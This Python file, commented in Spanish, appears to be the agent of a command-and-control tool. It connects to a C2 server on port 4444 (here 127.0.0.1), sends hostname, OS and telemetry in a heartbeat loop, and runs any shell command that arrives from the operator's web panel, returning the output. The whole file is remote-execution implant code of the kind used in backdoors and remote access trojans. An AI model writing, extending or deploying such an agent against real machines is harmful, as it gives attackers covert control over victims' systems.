import sys
import os
import socket
import json
import time
import platform

# Forzar inclusión del path actual para evitar errores de importación de submódulos
sys.path.append(os.path.dirname(os.path.abspath(__file__)))

from core.connection import AgentConnection
from core.protocol import pack_message, unpack_message
from core.Modules.shell import run_shell_command

C2_HOST = "127.0.0.1"
C2_PORT = 4444

def gather_telemetry():
    """Compila un JSON básico de telemetría de hardware."""
    return {
        "node_id": platform.node(),
        "telemetry": {
            "cpu_percent": 15.0, # Valor estático básico para evitar dependencias pesadas en el arranque
            "ram_used_mb": 2048,
            "ram_total_mb": 8192
        },
        "os_platform": platform.system(),
        "hostname": platform.node(),
        "ip_address": "127.0.0.1"
    }

def main():
    conn_manager = AgentConnection(C2_HOST, C2_PORT)
    print(f"[*] Inicializando agente en {platform.node()}...")

    while True:
        sock = conn_manager.connect()
        sock.settimeout(1.0)
        
        while True:
            try:
                # 1. Reportar estado y telemetría periódica al C2
                metrics = gather_telemetry()
                sock.sendall(pack_message("telemetry", metrics))
                
                # 2. Escuchar si la interfaz web envió algún comando
                try:
                    data = sock.recv(4096).decode('utf-8').strip()
                    if data:
                        instruction = unpack_message(data)
                        if instruction.get("action") == "execute":
                            cmd = instruction.get("command")
                            print(f"[!] Orden recibida desde el panel: {cmd}")
                            
                            # Exec y retorno inmediato
                            output = run_shell_command(cmd)
                            sock.sendall(pack_message("command_output", {"output": output}))
                except socket.timeout:
                    pass
                
                time.sleep(3) # Latido de red
                
            except (socket.error, ConnectionResetError):
                print("[-] Conexión con el servidor interrumpida.")
                break
            except KeyboardInterrupt:
                print("\n[-] Apagando el script.")
                conn_manager.close()
                sys.exit(0)

if __name__ == "__main__":
    main()